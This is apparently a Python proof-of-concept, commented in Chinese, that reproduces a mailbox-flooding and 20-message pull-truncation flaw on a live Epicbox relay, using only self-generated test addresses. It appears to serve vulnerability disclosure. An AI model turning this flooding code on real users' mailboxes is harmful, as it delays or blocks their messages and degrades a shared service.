#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Epicbox relay 邮箱洪泛 + /v1/pull 20 条窗口 队头阻塞 复现

依赖: pip install ecdsa base58

协议要点（epicbox_protocol 3.1.0 实测）
  GET  /v1/info  -> {"max_mailboxes_per_pull":64,"max_messages_per_mailbox":50,
                     "max_wait_seconds":25,"redeliver_after_seconds":30,
                     "challenge_single_use":true,"epicbox_protocol":"3.1.0"}
                     —— 注意：没有 max_messages_per_pull 字段
  POST /v1/post  {from, to, str, signature}
        from/to 是 base58check 地址; 收件人真正由 signature 覆盖的
        str.destination.public_key 决定; to 只是地址字符串
        -> 200 {"id":"...","ok":true}   （超 max_messages_per_mailbox 也照样收）
  POST /v1/pull  {mailboxes:[{address, challenge, signature}]}
        challenge = "ebh-<unix>-<hex>"，由该地址私钥签名，一次性
        -> 200 {"mailboxes":[{"address":..., "messages":[...]}]}
        单次硬性只回 20 条，响应无 truncated / more 字段

复现目的（可用性 / 逻辑缺陷，不是提权）：
  1) 干净基线：新邮箱投 10 条 -> +35s 一次 pull 拿全 10 条
  2) 截断：总量 25 条时 pull 只回 20 条，客户端无法感知还有更多
  3) 洪泛：受害邮箱 100+ 条后，后投的真实消息首投延迟从 ~35s 拉长到数分钟~数十分钟

安全约束：只对自己的测试地址投递，不要打真实用户收件箱。
"""
import argparse
import hashlib
import json
import time
import urllib.request

import base58
from ecdsa import SECP256k1, SigningKey, util
from ecdsa.util import sigencode_der

BASE = "https://epicbox.nonkyc.io"


# ---------- 密钥 / 地址 ----------
def sha256d(b: bytes) -> bytes:
    return hashlib.sha256(hashlib.sha256(b).digest()).digest()


def make_address(sk: SigningKey, version_bytes=(1, 0)) -> str:
    pub = sk.get_verifying_key().to_string("compressed")
    payload = bytes(version_bytes) + pub
    return base58.b58encode(payload + sha256d(payload)[:4]).decode()


def sign_msg(sk: SigningKey, msg: str) -> str:
    """低 S 归一化的 DER hex 签名"""
    der = sk.sign_deterministic(msg.encode(), hashfunc=hashlib.sha256,
                               sigencode=sigencode_der)
    r, s = util.sigdecode_der(der, SECP256k1.order)
    if s > SECP256k1.order // 2:
        s = SECP256k1.order - s
    return util.sigencode_der(r, s, SECP256k1.order).hex()


# ---------- HTTP ----------
def post_json(base: str, path: str, body: dict, timeout=30) -> dict:
    req = urllib.request.Request(
        base.rstrip("/") + path,
        data=json.dumps(body, separators=(",", ":")).encode(),
        headers={"Content-Type": "application/json", "User-Agent": "curl/8.18.0"},
        method="POST",
    )
    with urllib.request.urlopen(req, timeout=timeout) as r:
        return json.loads(r.read().decode("utf-8", "replace"))


def get_info(base: str) -> dict:
    req = urllib.request.Request(base.rstrip("/") + "/v1/info",
                                 headers={"User-Agent": "curl/8.18.0"})
    with urllib.request.urlopen(req, timeout=30) as r:
        return json.loads(r.read().decode("utf-8", "replace"))


# ---------- 投递 ----------
def post_one(base: str, sender_addr: str, sender_sk: SigningKey,
             dest_addr: str, salt: str, domain: str, port: int) -> dict:
    """投一条自签 slate；destination.public_key 决定真正收件箱"""
    slate = {
        "destination": {
            "public_key": dest_addr,
            "domain": domain,
            "port": port,
            "version_bytes": [1, 0],
        },
        "encrypted_message": "00",
        "salt": salt,
        "nonce": "00",
    }
    msg = json.dumps(slate, separators=(",", ":"))
    sig = sign_msg(sender_sk, msg)
    body = {
        "from": sender_addr,
        "to": f"{dest_addr}@{domain}:{port}",
        "str": msg,
        "signature": sig,
    }
    return post_json(base, "/v1/post", body)


# ---------- 拉取 ----------
def pull(base: str, sk: SigningKey, addr: str, wait_s: float = 2.6) -> dict:
    time.sleep(wait_s)  # redeliver_after_seconds=30，串行降速
    challenge = "ebh-%d-%s" % (int(time.time()), hashlib.sha256(addr.encode()).hexdigest()[:16])
    body = {"mailboxes": [{
        "address": addr,
        "challenge": challenge,
        "signature": sign_msg(sk, challenge),   # challenge 一次性，每次重签
    }]}
    return post_json(base, "/v1/pull", body)


def salit_of(msg: dict) -> str:
    try:
        return json.loads(msg["str"]).get("salt", "")
    except Exception:
        return ""


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default=BASE)
    ap.add_argument("--flood", type=int, default=15, help="第 2 步附加 flood 条数")
    ap.add_argument("--flood-big", type=int, default=0,
                    help="第 3 步给 victim 邮箱灌多少条（>=60 才容易看出阻塞）")
    args = ap.parse_args()

    info = get_info(args.base)
    print("[info]", json.dumps(info))
    domain = args.base.split("//", 1)[-1].split("/")[0].split(":")[0]
    port = 443

    # 自控身份：基线邮箱 W + flood 发送方 F + victim 探针邮箱 V
    w_sk = SigningKey.generate(curve=SECP256k1)
    w = make_address(w_sk)
    f_sk = SigningKey.generate(curve=SECP256k1)
    f = make_address(f_sk)
    v_sk = SigningKey.generate(curve=SECP256k1)
    v = make_address(v_sk)
    print("[addr] baseline W=%s\n[addr] flooder   F=%s\n[addr] victim    V=%s" % (w, f, v))

    # ---- 1) 干净基线：10 条 -> +35s 一次 pull 应拿全 ----
    t0 = time.time()
    for i in range(10):
        r = post_one(args.base, w, w_sk, w, "baseline-%02d" % i, domain, port)
        print("[post baseline %02d]" % i, r)
    print("[*] 等 35s 再做基线 pull（对照：无洪泛应 10/10 一次拿全）")
    time.sleep(35)
    got = pull(args.base, w_sk, w)
    msgs = got.get("mailboxes", [{}])[0].get("messages", [])
    print("[baseline pull] count=%d salts=%s" % (len(msgs), [salit_of(m) for m in msgs]))

    # ---- 2) 截断判据：再加 flood，总量仍 < max_messages_per_mailbox ----
    for i in range(args.flood):
        r = post_one(args.base, f, f_sk, w, "flood-%02d" % i, domain, port)
        print("[post flood %02d]" % i, r)   # 期望 200 ok，无 429 / mailbox full
    for n in range(3):
        got = pull(args.base, w_sk, w)
        msgs = got.get("mailboxes", [{}])[0].get("messages", [])
        print("[pull #%d] count=%d keys=%s" % (n + 1, len(msgs), sorted(got["mailboxes"][0].keys())))
        # 期望：count 恒为 20（若总条数 > 20），且响应中无 truncated/more

    # ---- 3) 延迟判据（可选）：给 V 灌大洪水，再投探针，记录首次出现时间 ----
    if args.flood_big:
        for i in range(args.flood_big):
            post_one(args.base, f, f_sk, v, "bigflood-%04d" % i, domain, port)
        probes = {}
        for i in range(10):
            salt = "probe-%02d" % i
            probes[salt] = time.time()
            post_one(args.base, v, v_sk, v, salt, domain, port)
        print("[*] 探针已投递，开始周期 pull 观察首次出现时间（Ctrl-C 结束）")
        seen = {}
        while len(seen) < len(probes):
            got = pull(args.base, v_sk, v, wait_s=5.0)
            msgs = got.get("mailboxes", [{}])[0].get("messages", [])
            now = time.time()
            for m in msgs:
                s = salit_of(m)
                if s in probes and s not in seen:
                    seen[s] = now - probes[s]
                    print("[probe %s] 首投延迟 %.1fs (attempt=%s)" % (s, seen[s], m.get("attempt")))
            print("[poll] count=%d total_seen=%d" % (len(msgs), len(seen)))
        print("[result]", json.dumps(seen, indent=2))


if __name__ == "__main__":
    main()